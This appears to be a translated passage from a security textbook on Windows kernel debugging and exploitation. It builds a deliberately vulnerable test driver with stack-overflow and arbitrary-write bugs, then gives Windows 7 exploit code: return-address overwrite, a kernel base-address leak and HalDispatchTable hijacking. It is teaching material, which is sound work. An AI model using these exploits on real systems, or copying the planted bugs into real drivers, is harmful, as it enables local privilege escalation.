以下是如何构建内核调试环境的描述。有两种内核调试方法，一种是以`Softice`为代表的本地内核调试，另一种是以`Windbg`为代表的双机内核调试。以`softice`为代表的本地内核调试已经存在很长时间了，它过去是由`icesoft`完成的。由于`softice`不再更新，`Windbg`双机内核调试已成为 WDK（Windows 驱动程序工具包）的官方调试工具。更重要的是，本地内核调试有许多限制，因此现在 Windows 内核调试通常通过`Windbg`双机调试进行。

要配置`Windbg`进行双机调试，需要分别配置主机和客户端。`Windbg`支持串口、火线和 USB 连接，客户端也可以使用虚拟机或真实物理机。

以下是 VMware 虚拟机串口的演示。首先，设置虚拟机的启动配置。在 Windows 7 之前，启动配置是通过`boot.ini`设置的。自 Windows 7 以来，启动配置由`bcdedit`命令管理。这里的客户端虚拟机版本是 Windows 10，虽然你也可以通过`bcdedit`设置调试启动，但更简单的方法是使用`msconfig`。

使用`Win+R`键组合打开“运行”对话框，输入“`msconfig`”，将出现如图 6.42 所示的对话框，选择“引导”选项卡，选择要设置为调试启动的启动项目，然后单击“高级选项”。
![](img/506531_1_En_6_Fig42_HTML.png)

图 6.42

`msconfig`窗口

在出现的对话框中（见图 6.43），勾选“调试”复选框，在“全局调试设置”部分，在“调试端口”下拉列表中选择“COM1”（串行端口 1）。在“波特率”下拉列表中，选择“115200”的波特率。此时，客户端设置完成，下一步是设置 VMware 虚拟机以添加串行端口。
![](img/506531_1_En_6_Fig43_HTML.png)

图 6.43

引导高级选项

打开虚拟机设置，单击“添加”按钮以添加新硬件，在出现的对话框中选择“串行端口”（见图 6.44），然后单击“完成”按钮。
![](img/506531_1_En_6_Fig44_HTML.png)

图 6.44

添加硬件向导

我们的操作创建了一个名为串行端口 2 的新串行端口（见图 6.45），因为 VMware 自带的虚拟打印机占用了串行端口 1。选择“打印机”并单击“移除”按钮以移除虚拟打印机。重复上述操作以成功创建串行端口 1。
![](img/506531_1_En_6_Fig45_HTML.png)

图 6.45

新建串行端口 2

在串行端口的右侧选择“使用命名管道”（见图 6.46）以使用命名管道。命名管道是 Windows 中的一种进程间通信方式，可以简单地理解为两个进程映射到一块共享内存。简而言之，VMware 提供了一种使用命名管道模拟串行端口的方法。选择“此端是服务器”和“另一端是应用程序”。
![](img/506531_1_En_6_Fig46_HTML.png)

图 6.46

设置“使用命名管道”

我们需要在主机端设置`Windbg`。选择“附加到内核”，并在右侧选择“COM”（见图 6.47）；选择“管道”并填写波特率和端口，这应与 VMware 虚拟机中的设置相同。
![](img/506531_1_En_6_Fig47_HTML.png)

图 6.47

选择“附加到内核”

启动调试后，`Windbg`等待客户端连接。连接成功后，`Windbg`会给出如图 6.48 和 6.49 所示的断点，这些是调试器主动抛出的断点。然后你可以使用`Windbg`来调试内核。
![](img/506531_1_En_6_Fig48_HTML.png)

图 6.48

`Windbg`等待重新连接

![](img/506531_1_En_6_Fig49_HTML.png)

图 6.49

`Windbg`给出断点

### 6.9.2 Windows 内核漏洞

由于内核代码权限的特殊性，内核漏洞通常比用户级漏洞更有价值。根据攻击路径，内核漏洞可分为本地访问或远程访问。对于本地访问，攻击者需要登录到目标计算机，这总是使用低权限账户完成的。因此，本地可访问的内核漏洞通常用于权限提升，这在渗透后测试中用于权限维持很常见。可以远程访问的内核漏洞更危险，例如著名的`CVE-2017-0144`（`MS-07-010`）、`CVE-2019-0708`等。这些是强大的漏洞，可用于远程获取最高系统权限。

然而，并非所有内核漏洞都能被有效利用。一般来说，漏洞有一个“特性”的术语，一些特性不好的漏洞虽然可以被触发，但难以甚至理论上不可能被利用。这些漏洞通常只能实现拒绝服务。根据 MSRC 的标准，本地拒绝服务不再被接受为漏洞。

通常远程触发的内核漏洞位于各种网络协议栈的内核驱动程序中，例如 SMB 协议的内核驱动程序`srv.sys`中的`CVE-2017-0144`漏洞，以及 RDP 协议的内核驱动程序`termdd.sys`中的`CVE-2019-0708`漏洞。用于权限提升的内核漏洞通常在 Windows GDI/GUI 内核模块`win32k.sys`、Windows 内核核心模块`ntoskrnl.exe`等内核模块中发现。这些模块中的漏洞需要以 Native API 的形式在本地触发。此外，系统自身或第三方驱动程序中的漏洞需要通过调用`DeviceIoControl`函数，以`IRP`的形式触发。



本书并非专门探讨 Windows 内核漏洞的著作，因此内容安排上更偏向于入门介绍，未深入过多技术细节。与此同时，漏洞利用技术在现实世界中变化迅速，写作时可能新颖未知的内容，待印刷出版并交到读者手中时或许已成旧闻。简而言之，微软在 Windows 的每次重大更新中都会针对已知的通用利用技术增加防护措施。例如，为应对`Win32k.sys`漏洞的高发态势，在沙箱进程中加入了`Win32k Filter`以阻止常见的 GDI/GUI 调用执行；在劫持内核对象`TypeIndex`技术中加入了`Object Header Cookie`；为内核态执行用户态 shellcode 启用了`SMEP`；池风水布局引入了新的分配算法`LFH`；针对 GDI 对象滥用引入了内存隔离机制等等。因此，攻防是一个动态演进的过程。

### 6.9.2.1 Windows 驱动开发简介

根据时间线，微软为驱动开发提供了三种模型：NT 风格、WDM 和 WDF。以下将描述如何配置 NT 风格的驱动开发环境。

首先，你需要安装`Visual Studio`，这是微软官方推荐的 Windows 驱动开发集成开发环境（IDE）。由于驱动调试环境涉及 Windows 10，建议使用`Visual Studio 2015`及以上版本进行开发，并且也应安装 Windows 10 或更高版本。Windows 驱动程序工具包（`WDK`）提供了驱动开发所需的头文件、库文件和工具链。`WDK`可在微软的硬件开发中心获取，并提供了安装和配置说明，因此我将不再详述`WDK`的安装步骤。

成功安装`WDK`后，打开`Visual Studio`并选择“创建新项目”。由于`WDK 10`默认使用`WDF`驱动模型，而`WDF`驱动模型将驱动分为内核模式驱动和用户模式驱动，并引入了`KMD`和`UMD`的概念。微软的意图是将旧内核驱动代码中与内核和硬件关联较少的部分提取到用户模式，以提高效率并减少攻击面。如果你只想编写一个简单的 NT 风格驱动，请选择“内核模式驱动程序，空 (UMDF V2)”。

项目创建后，即可开始编写漏洞程序。第一步是为驱动编写入口函数。因为任何程序，无论是常规的 Win32 程序还是 DLL，都需要一个函数作为入口点，该入口点将被首先调用并执行。对于 Windows 驱动，此入口点具有固定格式（参见图 6.50），对于一般链接器，默认函数名为`DriverEntry`。

![](img/506531_1_En_6_Fig50_HTML.png)

图 6.50

驱动入口点格式

`DriverEntry`函数的`DriverObject`参数代表当前驱动的驱动对象。由于 Windows 驱动开发中驱动依赖于设备，`IRP`操作的目标是设备，而设备实际执行的代码是驱动。

通常，驱动会创建一个或多个设备对象，这些设备对象与该驱动的驱动对象相关联。设备对象栈的结构参见图 6.51，以及当`IRP`到达时，与设备对象关联的驱动代码的实际执行情况。

![](img/506531_1_En_6_Fig51_HTML.png)

图 6.51

设备对象栈结构

因此，我们的驱动需要编写以下入口函数。

```c
#include <ntddk.h>

#define DEBUG FALSE

PDEVICE_OBJECT DeviceObject = NULL;
UNICODE_STRING SymbolLinkName = { 0 };

NTSTATUS DispatchSucess(PDEVICE_OBJECT DevicePtr, PIRP IrpPtr) {
    IrpPtr->IoStatus.Status = STATUS_SUCCESS;
    IrpPtr->IoStatus.Information = 0;
    IoCompleteRequest(IrpPtr, 0);
    return STATUS_SUCCESS;
}

NTSTATUS DispatchControl(PDEVICE_OBJECT DevicePtr, PIRP IrpPtr) {
    UNREFERENCED_PARAMETER(DevicePtr);
    PIO_STACK_LOCATION CurIrpStack;
    ULONG ReadLength, WriteLength;
    NTSTATUS status = STATUS_UNSUCCESSFUL;

    CurIrpStack = IoGetCurrentIrpStackLocation(IrpPtr);
    ReadLength = CurIrpStack->Parameters.Read.Length;
    WriteLength = CurIrpStack->Parameters.Write.Length;

    // Vulnerability code
}

NTSTATUS DispatchUnload(PDRIVER_OBJECT DriverObject) {
    UNREFERENCED_PARAMETER(DriverObject);
    IoDeleteDevice(DeviceObject);
    IoDeleteSymbolicLink(&SymbolLinkName);
    return STATUS_SUCCESS;
}

NTSTATUS DriverEntry(_In_ PDRIVER_OBJECT DriverObject, _In_ PUNICODE_STRING RegistryPath) {
    UNICODE_STRING DeviceObjName = { 0 };
    NTSTATUS status = 0;
    UNREFERENCED_PARAMETER(RegistryPath);

#if DEBUG
    __debugbreak();
#endif

    RtlInitUnicodeString(&DeviceObjName, L"\\Device\\target_device");
    status = IoCreateDevice(DriverObject,
                            0,
                            &DeviceObjName,
                            FILE_DEVICE_UNKNOWN,
                            0,
                            FALSE,
                            &DeviceObject);
    if (!NT_SUCCESS(status)) {
        DbgPrint("Create Device Failed\n");
        RtlFreeUnicodeString(&DeviceObjName);
        return STATUS_FAILED_DRIVER_ENTRY;
    }

    DeviceObject->Flags |= DO_BUFFERED_IO;

    RtlInitUnicodeString(&SymbolLinkName, L"\\??\\target_symbolic");
    status = IoCreateSymbolicLink(&SymbolLinkName, &DeviceObjName);
    if (!NT_SUCCESS(status)) {
        DbgPrint("Create SymbolicLink Failed\n");
        IoDeleteDevice(DeviceObject);
        RtlFreeUnicodeString(&SymbolLinkName);
        RtlFreeUnicodeString(&DeviceObjName);
        return STATUS_FAILED_DRIVER_ENTRY;
    }

    for (INT i = 0; i < IRP_MJ_MAXIMUM_FUNCTION; i++) {
        DriverObject->MajorFunction[i] = DispatchSucess;
    }

    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = DispatchControl;
    DriverObject->DriverUnload = (PDRIVER_UNLOAD)DispatchUnload;

    return STATUS_SUCCESS;
}
```

首先，使用`IoCreateDevice`函数创建一个设备对象，以与当前驱动对象关联。然后，需要通过`IoCreateSymbolicLink`函数创建一个符号链接。创建此符号链接对象是为了将先前创建的设备对象暴露给用户态。默认情况下，设备对象位于`\Device`目录中，而 Win32 API 只能访问`\GLOBAL??`目录的内容。通过在`\GLOBAL??`中创建指向`\Device`目录中设备对象的符号链接，Win32 API 即可访问该设备。

接着，为设备设置`DO_BUFFERED_IO`标志，这表明该设备使用缓冲模式与用户空间程序交互。Windows 提供了三种与设备交互的方式，此处不再赘述。

下一步是为驱动对象设置分发函数。当通过不同函数向设备对象发送请求时，驱动将收到带有不同`MajorCode`的`IRP`请求包。`MajorCode`由函数自动设置，例如，当使用`DeviceIoControl`函数时，驱动收到`MajorCode`为`IRP_MJ_DEVICE_CONTROL`的请求。当驱动收到这些`IRP`请求时，会自动调用相应的分发函数。程序只需将`MajorCode`为`IRP_MJ_DEVICE_CONTROL`的分发函数设置好，其他`MajorFunction`可以设置为直接返回。

此外，函数中未使用的参数需要使用`UNREFERENCED_PARAMETER`宏进行标识，这是一个空宏，因为驱动在编译时会将警告视为错误，没有它将无法编译。

### 6.9.2.2 编写栈溢出示例



实际的漏洞代码被添加到 `IRP_MJ_DEVICE_CONTROL` 的 `MajorFunction` 中的以下部分。我们首先编写一个需要从用户态接收传入数据的栈溢出漏洞的示例代码。因此，我们设计了以下结构来存储要传输的数据及其大小。

```c
typedef struct _CONTROL_PACKET {
    union {
        struct {
            INT64 BufferSize;
            INT8 Buffer[100];
        } _SOF;
    } Parameter;
} CONTROL_PACKET, *PCONTROL_PACKET;
```

设计另一个 IOCTL 代码，该代码将传递给 `DeviceIoControl` 函数，并最终在 `IRP_MJ_DEVICE_CONTROL` 的 `MajorFunction` 中接收。

```c
#define CODE_SOF 0x803
#define SOF_CTL_CODE \
    (ULONG)CTL_CODE(FILE_DEVICE_UNKNOWN, CODE_SOF, METHOD_BUFFERED, FILE_READ_DATA|FILE_WRITE_DATA)
```

IOCTL 代码只是一个整数值，但按含义分为 4 个字段。`CTL_CODE` 宏只是一个移位操作，可用于定义我们的 IOCTL 代码。由于我们的驱动程序不驱动任何硬件，我们需要指定 `FILE_DEVICE_UNKNOWN` 类型。`METHOD_BUFFERED` 表示我们将与缓冲 I/O 模型进行交互，而 `CODE_SOF` 是我们需要设置的值，只要它不与 Windows 保留值冲突，就可以完全自定义。

此外，我们将以下代码添加到 `IRP_MJ_DEVICE_CONTROL` 的 `MajorFunction`，即 `DispatchControl` 函数中。

```c
NTSTATUS DispatchControl(PDEVICE_OBJECT DevicePtr, PIRP IrpPtr) {
    UNREFERENCED_PARAMETER(DevicePtr);
    PIO_STACK_LOCATION CurIrpStack;
    ULONG ReadLength, WriteLength;
    PCONTROL_PACKET PacketPtr = NULL;
    INT8 StackBuffer[0x10];
    INT64 BufferSize = 0;

    CurIrpStack = IoGetCurrentIrpStackLocation(IrpPtr);
    ReadLength = CurIrpStack->Parameters.Read.Length;
    WriteLength = CurIrpStack->Parameters.Write.Length;

    // Vulnerability code
    PacketPtr = (PCONTROL_PACKET)IrpPtr->AssociatedIrp.SystemBuffer;
    BufferSize = PacketPtr->Parameter._SOF.BufferSize;
    RtlCopyMemory(StackBuffer, PacketPtr->Parameter._SOF.Buffer, BufferSize);

    IrpPtr->IoStatus.Status = STATUS_SUCCESS;
    IrpPtr->IoStatus.Information = sizeof(CONTROL_PACKET);
    IoCompleteRequest(IrpPtr, 0);
    return STATUS_SUCCESS;
}
```

此函数接收 I/O 管理器传递的 IRP 包作为参数。IRP 包是一个多层栈结构，为此，需要使用 `IoGetCurrentIrpStackLocation` 来获取当前的 IRP 栈结构。IRP 栈中有一个名为 `Parameters` 的联合体，它将根据 IRP 的类型而成为不同的结构。这里，由于我们使用的是缓冲 I/O 模式，我们可以通过 `IrpPtr->AssociatedIrp.SystemBuffer` 获取指向数据的指针，然后通过在栈中声明一个缓冲区并调用 `RtlCopyMemory` 函数来实现一个栈溢出示例。

### 6.9.2.3 编写任意地址写入示例

与栈溢出类似，我们也设计一个传输数据结构来传递数据，并定义一个 IOCTL 值。

```c
#define CODE_WAA 0x801
#define WAA_CTL_CODE \
    (ULONG)CTL_CODE(FILE_DEVICE_UNKNOWN,CODE_WAA,METHOD_BUFFERED,FILE_READ_DATA|FILE_WRITE_DATA)

typedef struct _CONTROL_PACKET {
    union {
        struct {
            INT64 Where;
            INT64 What;
        } _AAW;
    } Parameter;
} CONTROL_PACKET, *PCONTROL_PACKET;
```

同样，将漏洞代码添加到 `IRP_MJ_DEVICE_CONTROL` 的 `MajorFunction` 中，其中实现了一个任意地址写入示例，此处不详细展开。

```c
NTSTATUS DispatchControl(PDEVICE_OBJECT DevicePtr, PIRP IrpPtr) {
    UNREFERENCED_PARAMETER(DevicePtr);
    PIO_STACK_LOCATION CurIrpStack;
    ULONG ReadLength, WriteLength;
    PCONTROL_PACKET PacketPtr = NULL;
    INT64 WhatValue = 0;
    INT64 WhereValue = 0;

    CurIrpStack = IoGetCurrentIrpStackLocation(IrpPtr);
    ReadLength = CurIrpStack->Parameters.Read.Length;
    WriteLength = CurIrpStack->Parameters.Write.Length;

    // Vulnerability code
    PacketPtr = (PCONTROL_PACKET)IrpPtr->AssociatedIrp.SystemBuffer;
    WhatValue = PacketPtr->Parameter._AAW.What;
    WhereValue = PacketPtr->Parameter._AAW.Where;
    *((PINT64)WhereValue) = WhatValue;

    IrpPtr->IoStatus.Status = STATUS_SUCCESS;
    IrpPtr->IoStatus.Information = sizeof(CONTROL_PACKET);
    IoCompleteRequest(IrpPtr, 0);
    return STATUS_SUCCESS;
}
```

### 6.9.2.4 加载内核驱动程序

所使用的示例都是 NT 驱动程序，因此我们只描述如何加载 NT 驱动程序。它们加载起来相对简单，通过将它们注册为系统服务来加载，这些服务由名为 `services.exe` 的服务控制管理器进程管理，该进程也是通过调用 `NtLoadDriver` 函数在内部加载的。当然，并非每个进程都可以通过调用 `NtLoadDriver` 来加载内核驱动程序，但 Windows 操作系统中存在一个名为 `SeLoadDriverPrivilege` 的特权，该特权仅对具有系统权限的令牌可用。

在本节中，驱动程序也是通过最正式的 SCM 注册服务方式加载的。

```c
hServiceManager = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
if (NULL == hServiceManager) {
    printf("OpenSCManager Fail: %d\n", GetLastError());
    return 0;
}

hDriverService = CreateServiceA(hServiceManager,
    ServiceName,
    ServiceName,
    SERVICE_ALL_ACCESS,
    SERVICE_KERNEL_DRIVER,
    SERVICE_DEMAND_START,
    SERVICE_ERROR_IGNORE,
    DriverPath,
    NULL,NULL,NULL,NULL,NULL);

if (NULL == hDriverService) {
    ErrorCode = GetLastError();
    if (ErrorCode != ERROR_IO_PENDING && ErrorCode != ERROR_SERVICE_EXISTS) {
        printf("CreateService Fail: %d\n", ErrorCode);
        ErrorExit();
    } else {
        printf("Service is exist\n");
    }
    hDriverService = OpenServiceA(hServiceManager, ServiceName, SERVICE_ALL_ACCESS);
    if (NULL == hDriverService) {
        printf("OpenService Fail: %d\n", GetLastError());
        return 0;
    }
}

ErrorCode = StartServiceA(hDriverService, NULL, NULL);
if (FALSE == ErrorCode) {
    ErrorCode = GetLastError();
    if (ErrorCode != ERROR_SERVICE_ALREADY_RUNNING) {
        printf("StartService Fail: %d\n", ErrorCode);
        return 0;
    }
}
return 0;
```

调用 `OpenSCManager` 打开 SCM，获取一个句柄，然后使用该句柄调用 `CreateService` 来创建一个服务。如果服务已经创建，`CreateService` 函数将返回 `NULL`，此时需要调用 `OpenService` 函数来打开现有服务。一旦获得服务的句柄，下一步就是启动服务，其驱动程序即被加载。

由于较高版本 Windows 中的 DSE（驱动程序签名强制）保护，我们无法直接加载自己编写的示例驱动程序。如果尝试加载未签名的驱动程序，它将在服务启动时返回失败。因此，需要在禁用 DSE 的模式下启动服务。在 Windows 中，转到“设置”窗口，选择“更新和安全” → “恢复” → “高级启动”；选择“疑难解答” → “高级选项”。接下来选择“启动设置 → 7) 禁用驱动程序签名强制”。

### 6.9.2.5 Windows 7 内核漏洞利用

我们选择 Windows 7 作为 Windows 内核漏洞利用的起点，因为 Windows 7 操作系统缺乏针对内核漏洞利用的保护。可以说，Windows 7 对内核漏洞利用是毫无防备的。

Windows 7 用于内核利用的优势如下。首先，内核空间中存在可执行内存，尽管 Windows 7 引入了 DEP（数据执行保护），但它并未将此漏洞缓解措施引入内核空间。可执行的内核池内存为我们提供了将 shellcode 存储在内核空间中的想象空间。其次，Windows 7 内核在执行级别上没有将具有 ring0 权限的内存页与具有 ring3 权限的内存页隔离开来。换句话说，我们可以预先通过 `VirtualAlloc` 等函数在用户态手动将一个可执行内存页映射到用户空间，然后从内核空间跳转到我们映射的用户内存页执行它（这必须在相同的进程上下文中），这再次为存储 shellcode 提供了想象空间。



此外，一些原生 API 可能会泄露内核模块的地址。这些原生 API 并非设计供用户直接使用，它们对应于某些内核 API，因此部分 API 在设计时并未考虑内核地址泄露的问题。例如，`NtQuerySystemInformation`函数的`SystemModuleInformation`功能可以获取内核模块的基址信息（参见图 6.52）。

![](img/506531_1_En_6_Fig52_HTML.png)

图 6.52

`NtQuerySystemInformation`的结构

在为 Windows 7 驱动程序示例生成代码时，请注意，要为 Visual Studio 项目设置目标平台，需要将目标操作系统版本设置为 Windows 7，目标平台设置为桌面。

##### 1. 内核栈溢出利用

内核栈溢出的利用相对简单，只需覆盖内核栈的返回地址即可。读者对栈溢出已有很好的理解，因此此处不再赘述。通过反汇编分析，我们确定内核溢出空间为 0x28 字节，因此编写了以下代码。

```c
hDevice = CreateFile(DEVICE_SYMBOLIC_NAME, GENERIC_ALL, 0, 0, OPEN_EXISTING, FILE_ATTRIBUTE_SYSTEM, 0);
if (hDevice == INVALID_HANDLE_VALUE) {
    DWORD ErrorCode = GetLastError();
    printf("CreateFile = %d\n", ErrorCode);
    return 0;
}
Packet.Parameter._SOF.Buffersize = 0x28 + 0x8;
for (size_t i = 0; i < 0x28; i++) {
    Packet.Parameter._SOF.Buffer[i] = 0x41;
}
Address = VirtualAlloc(NULL, 0x1000, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
RtlCopyMemory(Address, "\xCC\xCC", 2);
*(PINT64)&Packet.Parameter._SOF.Buffer[0x28] = (INT64)Address;
if (!DeviceIoControl(hDevice, WAA_CTL_CODE, &Packet, sizeof(Packet), &Packet, sizeof(Packet), &BytesReturn, 0)) {
    DWORD ErrorCode = GetLastError();
    printf("DeviceIoControl = %d\n", ErrorCode);
    return 0;
}
```

在利用代码中，我们首先调用`CreateFile`函数，传入设备的符号链接名，打开设备对象并获取句柄。然后我们填充 28 字节的垃圾数据，这可以通过分析栈溢出点计算得出。在 0x28 字节之后是实际要覆盖的返回地址，我们需要通过`VirtualAlloc`函数在用户态分配一块可执行内存，并将返回地址设置为这块内存的地址。

当内核驱动程序执行复制操作时，它会用用户态分配的、具有读写执行权限的内存地址覆盖栈上的返回地址。这隐含的原因是内核驱动程序的进程上下文与调用进程的上下文相同。

```
kd> !process fffffa80`1ba2b7d0 0
PROCESS fffffa801ba2b7d0
SessionId: 1  Cid: 0bbc    Peb: 7fffffdb000  ParentCid: 0d60
    DirBase: 168fc000  ObjectTable: fffff8a001ff3b80  HandleCount:   8.
    Image: usermode.exe
kd> .process
Implicit process is now fffffa80`1ba2b7d0
kd> !process fffffa80`1ba2b7d0 0
PROCESS fffffa801ba2b7d0
SessionId: 1  Cid: 0bbc    Peb: 7fffffdb000  ParentCid: 0d60
    DirBase: 168fc000  ObjectTable: fffff8a001ff3b80  HandleCount:   8.
```

当内核驱动程序从函数栈返回时，它会跳转到用户态分配的内存空间执行，如图 6.53 所示。

##### 2. 内核任意地址写入漏洞利用

对于任意地址写入漏洞利用，重点在于找到一个可以劫持程序流程的位置。例如，C++程序的虚表可能是一个绝佳的目标，尽管 Windows 内核空间中没有 C++虚表，但有许多类似的数据结构，其中最著名的是 NT 模块中的`HalDispatchTable`。

![](img/506531_1_En_6_Fig53_HTML.png)

图 6.53

函数栈

`HalDispatchTable`是一个全局函数指针表。

```c
HAL_DISPATCH HalDispatchTable = {
    HAL_DISPATCH_VERSION,
    xHalQuerySystemInformation,
    xHalSetSystemInformation,
    xHalQueryBusSlots,
    0,
    xHalExamineMBR,
    xHalIoAssignDriveLetters,
    xHalIoReadPartitionTable,
    xHalIoSetPartitionInformation,
    xHalIoWritePartitionTable,
    xHalHandlerForBus,
    xHalReferenceHandler,
    xHalReferenceHandler,
    xHalInitPnpDriver,
    xHalInitPowerManagement,
    (pHalGetDmaAdapter) NULL,
    xHalGetInterruptTranslator,
    xHalStartMirroring,
    xHalEndMirroring,
    xHalMirrorPhysicalMemory,
    xHalEndOfBoot,
    xHalMirrorPhysicalMemory
};
```

通常，程序可以通过调用`NtQueryIntervalProfile`函数来触发它，因为`NtQueryIntervalProfile`内部调用了`KeQueryIntervalProfile`函数，参见图 6.54。`KeQueryIntervalProfile`调用了`HalDispatchTable`中的`xHalQuerySystemInformation`函数。

![](img/506531_1_En_6_Fig54_HTML.png)

图 6.54

从`NtQueryIntervalProfile`到`KeQueryIntervalProfile`的控制流图

以下是一个示例，用于实验通过`HalDispacthTable`将控制流劫持到用户地址空间中的 shellcode，从而利用内核任意地址写入漏洞。此过程与之前的栈溢出类似，也是一个相对简单的漏洞利用。但是，需要首先通过前言中描述的函数泄露 NT 模块的地址，以获取`HalDispacthTable`的地址，参见图 6.55。

![](img/506531_1_En_6_Fig55_HTML.png)

图 6.55

从`NtQueryIntervalProfile`到`xHalQuerySystemInformation`的控制流图

我们编写的通过`NtQuerySystemInformation`函数泄露 NT 模块的代码如下。

```c
PVOID leak_nt_module(VOID) {
    DWORD ReturnLength = 0;
    PSYSTEM_MODULE_INFORMATION ModuleBlockPtr = NULL;
    NTSTATUS Status = 0;
    DWORD i = 0;
    PVOID ModuleBase = NULL;
    PCHAR ModuleName = NULL;

    Status = NtQuerySystemInformation(SystemModuleInformation, NULL, 0, &ReturnLength);
    ModuleBlockPtr = (PSYSTEM_MODULE_INFORMATION)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, ReturnLength);
    Status = NtQuerySystemInformation(SystemModuleInformation, ModuleBlockPtr, ReturnLength, &ReturnLength);
    if (!NT_SUCCESS(Status)) {
        printf("NtQuerySystemInformation failed %x\n", Status);
        return NULL;
    }
    for (i = 0; i < ModuleBlockPtr->ModulesCount; i++) {
        PVOID ModuleBase = ModuleBlockPtr->Modules[i].ImageBaseAddress;
        PCHAR ModuleName = ModuleBlockPtr->Modules[i].Name;
        if(!strcmp("\crSystemRoot\crsystem32\crntoskrnl.exe", ModuleName))
            return ModuleBase;
    }
    return NULL;
}
```

`NtQuerySystemInformation`是一个根据`SystemInformation`参数确定返回值类型的函数，这是 Windows 中许多 API 的设计方式。因此，我们首先在第一次调用此函数时传递一个大小为 0 的缓冲区，它会返回实际需要的缓冲区大小作为`ReturnLength`，然后根据返回的大小分配实际缓冲区并进行第二次调用。

需要手动定义`NtQuerySystemInformation`函数的原型、传入参数的结构等。这些数据结构和函数声明可以在各种 Windows 头文件中找到。具体代码如下。

```c
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)

typedef struct SYSTEM_MODULE {
    ULONG Reserved1;
    ULONG Reserved2;
#ifdef _WIN64
    ULONG Reserved3;
#endif
    PVOID ImageBaseAddress;
    ULONG ImageSize;
    ULONG Flags;
    WORD Id;
    WORD Rank;
    WORD w018;
    WORD NameOffset;
    CHAR Name[255];
} SYSTEM_MODULE, *PSYSTEM_MODULE;

typedef struct SYSTEM_MODULE_INFORMATION {
    ULONG ModulesCount;
    SYSTEM_MODULE Modules[1];
} SYSTEM_MODULE_INFORMATION, *PSYSTEM_MODULE_INFORMATION;

typedef enum _SYSTEM_INFORMATION_CLASS {
    SystemModuleInformation = 11
} SYSTEM_INFORMATION_CLASS;

extern "C" NTSTATUS NtQuerySystemInformation(
    __in SYSTEM_INFORMATION_CLASS SystemInformationClass,
    __inout PVOID SystemInformation,
    __in ULONG SystemInformationLength,
    __out_opt PULONG ReturnLength
);
```



`NtQuerySystemInformation`函数原型的声明需要添加`extern "C"`辅助声明，因为 Visual Studio 为驱动项目生成的代码文件默认是`*.cpp`，并以 C++方式编译，但函数符号在 C++中编译时会包含类信息，导致在链接时无法在对应的 lib 文件中找到该函数。当然，也可以将`*.cpp`后缀改为`*.c`，这样就不需要`extern "C"`了。

打开项目属性页，选择“链接器 → 输入”，在“附加依赖项”中添加`ntdll.lib`，因为`NtQuerySystemInformation`函数是从`ntdll.dll`导出的。当然，也可以使用 Visual Studio 的编译器宏来添加库。

我们成功获取了 NT 模块的基地址（参见图 6.56）。使用函数泄漏内核模块地址或其他对象地址的其他方法类似，此处不再重复。关于其他方法的更多信息，我们建议在 Github 上搜索名为`windows_kernel_address_leaks`的开源项目，该项目提供了很好的总结。

![图 6.56](img/506531_1_En_6_Fig56_HTML.png)

**图 6.56** NT 模块的基地址

总之，我们编写了以下利用代码。

```cpp
PVOID leak_nt_module(VOID) {
    DWORD ReturnLength = 0;
    PSYSTEM_MODULE_INFORMATION ModuleBlockPtr = NULL;
    NTSTATUS Status = 0;
    DWORD i = 0;
    PVOID ModuleBase = NULL;
    PCHAR ModuleName = NULL;

    Status = NtQuerySystemInformation(SystemModuleInformation, NULL, 0, &ReturnLength);
    ModuleBlockPtr = (PSYSTEM_MODULE_INFORMATION)HeapAlloc(GetProcessHeap(),
        HEAP_ZERO_MEMORY, ReturnLength);
    Status = NtQuerySystemInformation(SystemModuleInformation, ModuleBlockPtr,
        ReturnLength, &ReturnLength);
    if (!NT_SUCCESS(Status)) {
        printf("NtQuerySystemInformation failed %x\n", Status);
        return NULL;
    }

    for (i = 0; i < ModuleBlockPtr->ModulesCount; i++) {
        PVOID ModuleBase = ModuleBlockPtr->Modules[i].ImageBaseAddress;
        PCHAR ModuleName = ModuleBlockPtr->Modules[i].Name;
        if(!strcmp("\crSystemRoot\crsystem32\crntoskrnl.exe", ModuleName))
            return ModuleBase;
    }
    return NULL;
}

int main() {
    HANDLE hDevice = NULL;
    CONTROL_PACKET Packet = {0};
    DWORD BytesReturn = 0;
    LPVOID Address = NULL;
    PVOID NtBase = NULL;

    NtBase = leak_nt_module();
    hDevice = CreateFile(DEVICE_SYMBOLIC_NAME,
        GENERIC_ALL,
        0,
        0,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_SYSTEM,
        0);
    if (hDevice == INVALID_HANDLE_VALUE) {
        DWORD ErrorCode = GetLastError();
        printf("CreateFile = %d\n", ErrorCode);
        return 0;
    }

    Address = VirtualAlloc(NULL, 0x1000, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    RtlCopyMemory(Address, "\xCC\xCC", 2);

    Packet.Parameter._AAW.Where = (INT64)NtBase + 0x1e9c30 + 0x8;
    Packet.Parameter._AAW.What = (INT64)Address;
    if (!DeviceIoControl(hDevice, WAA_CTL_CODE, &Packet, sizeof(Packet), &Packet,
        sizeof(Packet), &BytesReturn, 0)) {
        DWORD ErrorCode = GetLastError();
        printf("DeviceIoControl = %d\n", ErrorCode);
        return 0;
    }

    *(PINT64)((INT64)Address + 8) = (INT64)Address + 8;
    NtQueryIntervalProfile(ProfileTotalIssues, (PULONG)(INT64)Address + 8);
    system("pause");
    return 0;
}
```

我们通过逆向工程推导出 NT 模块中`HalDispacthTable`的偏移量为`0x1e9c30`，而`xHalQuerySystem-Information`是`HalDispacthTable`中的第二个函数。由于图 6.57 中的逻辑存在于`NtQueryIntervalProfile`函数中，因此需要在用户态内存空间中进行一些设置。

![图 6.57](img/506531_1_En_6_Fig57_HTML.png)

**图 6.57** 汇编代码

总之，利用代码类似于栈溢出利用，相对简单。其思路是通过向任意地址写入数据来找到控制程序执行流程的数据结构。

`HalDispacthTable`中可利用的函数指针不仅仅是`xHalQuerySystemInformation`；Windows 内核中可用的数据结构也比`HalDispacthTable`更多，例如在`win32k.sys`模块中，大量函数使用类似的全局指针表进行调用（参见图 6.58）。

![图 6.58](img/506531_1_En_6_Fig58_HTML.png)

**图 6.58** 全局指针表

这里我们选择一个控制流程简单的函数作为示例，例如`NtGdiDdDIAcquireKeyedMutex`，它从`win32k`中的全局函数表调用（参见图 6.59）。

![图 6.59](img/506531_1_En_6_Fig59_HTML.png)

**图 6.59** 从 win32k 中的全局函数表调用

以下是利用代码。

```cpp
